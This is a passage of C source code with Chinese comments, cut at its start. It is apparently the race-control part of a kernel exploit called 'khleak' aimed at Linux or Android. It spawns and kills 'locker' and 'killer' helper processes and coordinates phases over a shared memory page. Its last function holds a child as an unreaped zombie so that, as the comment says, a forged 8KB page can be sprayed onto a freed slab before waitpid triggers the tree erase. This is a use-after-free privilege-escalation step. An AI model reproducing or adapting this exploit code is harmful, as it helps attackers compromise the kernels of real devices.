	if (pthread_create(&exec_thread, NULL, exec_fn, (void *)0))
		_exit(114);

	ipc->phase = 1;

	/*
	 * ###############################################################
	 * #  【必须自己盯着父进程】                                      #
	 * #                                                             #
	 * #  locker / killer 的父进程是【本函数所在的 race_child】，      #
	 * #  不是 khleak 主进程。它们的自退条件是 getppid() == 1。    #
	 * #                                                             #
	 * #  若不在这里退出：                                            #
	 * #    khleak 主被中途杀（Ctrl-C / adb 断 / 软重启）           #
	 * #      → race_child 成了孤儿但仍 for(;;) pause() 不息       #
	 * #      → locker 的 PPID 仍是 race_child（≠1）                #
	 * #      → getppid()==1 失效，三个 locker 永久 120MB mprotect  #
	 * #                                                             #
	 * #  实测：这就是“软重启后残留进程不停烧 CPU”的来源。            #
	 * #                                                             #
	 * #  【不影响时序】
	 * #  本循环在 ipc->phase = 1（已就绪）之后，而子进程主体在  #
	 * #  整个竞态里本来就只是 pause() 等待被 SIGKILL。改为定时检查  #
	 * #  父进程，不碰 mprotect 临界区、不碰 killer 的 ESRCH 轮询。  #
	 * #                                                             #
	 * #  一旦本进程退出，locker/killer 会重 parent 到 init       #
	 * #  （PPID = 1），它们自己的 getppid()==1 检查就能生效了。   #
	 * ###############################################################
	 */
	for (;;) {
		struct timespec d = { .tv_sec = 0, .tv_nsec = 50000000 };

		if (getppid() == 1)
			_exit(0);
		nanosleep(&d, NULL);
	}
}

/* ------------------------------------------------------------------ 控制 */

void race_ipc_alloc(void)
{
	ipc = mmap(NULL, 4096, PROT_READ | PROT_WRITE,
		   MAP_SHARED | MAP_ANONYMOUS, -1, 0);
	if (ipc != MAP_FAILED)
		memset(ipc, 0, 4096);
}

void race_set_self(const char *path)
{
	g_self_path = path;
}

void race_set_phase(int v)
{
	if (ipc)
		ipc->phase = v;
}

int race_wait_phase(int want)
{
	for (int i = 0; i < 600; i++) {
		struct timespec pause = { .tv_nsec = 50000000 };

		if (ipc && ipc->phase >= want)
			return 0;
		nanosleep(&pause, NULL);
	}
	return -1;
}

void race_reset(void)
{
	g_go = 0;
	g_stop = 0;
	g_lockers = 0;
	g_in_mprotect = 0;
	g_exec_tid = 0;
	g_arm = 0;
	g_timers_ready = 0;
	for (int i = 0; i < RACE_NLOCKERS; i++) {
		g_locker_n[i] = 0;
		for (int k = 0; k < RACE_LOG_N; k++)
			g_locker_us[i][k] = 0;
	}
	if (ipc) {
		ipc->phase = 0;
		ipc->nhelpers = 0;
		ipc->lockers = 0;
	}
}

void race_stop_helpers(void)
{
	if (!ipc)
		return;
	g_stop = 1;
	for (int i = 0; i < ipc->nhelpers && i < RACE_MAXHELPERS; i++) {
		pid_t p = ipc->helpers[i];

		if (p > 0) {
			kill(p, SIGKILL);
			/*
			 * 等它真的消失。单个 locker 正在做 120MB mprotect 时，
			 * SIGKILL 只是挂起，要等这次 mprotect 结束（可达数百 ms）。
			 * 原来只等 500ms，经常等不到 → 下一轮叠加。
			 */
			for (int k = 0; k < 200; k++) {	/* 200 x 10ms = 2s */
				if (!pid_is_ours(p))
					break;
				usleep(10000);
			}
		}
		ipc->helpers[i] = 0;
	}
	ipc->nhelpers = 0;
}

/*
 * 扫一遍所有曾 spawn 过的 helper，SIGKILL 并等它们真的消失。
 *
 * 返回仍然存活的个数。关键点：单个 locker 可能要几百 ms 才能从
 * 120MB 的 mprotect 里出来，所以这里给 3 秒，远宽于 stop_helpers 的 500ms。
 */
int race_sweep_helpers(void)
{
	int alive = 0, w = 0;

	for (int i = 0; i < g_ntracked; i++) {
		pid_t p = g_tracked[i];
		int left = 0;

		if (p <= 0)
			continue;
		/*
		 * 【必须先用 comm 确认】
		 * 否则 pid 被回收后可能已经属于别的进程，
		 * kill(pid,0) 成功就会被误当成残留 helper 杀掉。
		 */
		if (!pid_is_ours(p))
			continue;	/* 已退出，或 pid 已归别人 */

		(void)kill(p, SIGKILL);
		for (int k = 0; k < 300; k++) {	/* 300 x 10ms = 3s */
			if (!pid_is_ours(p)) {
				left = 0;
				break;
			}
			left = 1;
			usleep(10000);
		}
		if (left) {
			alive++;
			g_tracked[w++] = p;   /* 保留，下轮再试 */
		} else {
			LOG("[guard] helper %d 已退出", (int)p);
		}
	}
	g_ntracked = w;
	return alive;
}

int race_tracked_helpers(void)
{
	return g_ntracked;
}

/*
 * 等子进程变成僵尸，但【不回收】。
 *
 * WNOWAIT 是关键：僵尸还在时 timer_queues 仍未被 release_task() 走过，
 * 我们因此有机会把伪造好的 8KB 页铺到那块已经被 free 的 slab 上，
 * 然后才 waitpid() 真正触发 rb_erase。
 */
int race_wait_zombie(pid_t child, int *status_out)
{
	for (int i = 0; i < 400; i++) {
		siginfo_t info;
		struct timespec pause = { .tv_nsec = 50000000 };

		memset(&info, 0, sizeof(info));
		if (waitid(P_PID, (id_t)child, &info,
			   WEXITED | WNOHANG | WNOWAIT))
			return -1;
		if (info.si_pid == child) {
			*status_out = info.si_status;
			return info.si_code;
		}
		nanosleep(&pause, NULL);
	}
	return 0;
}
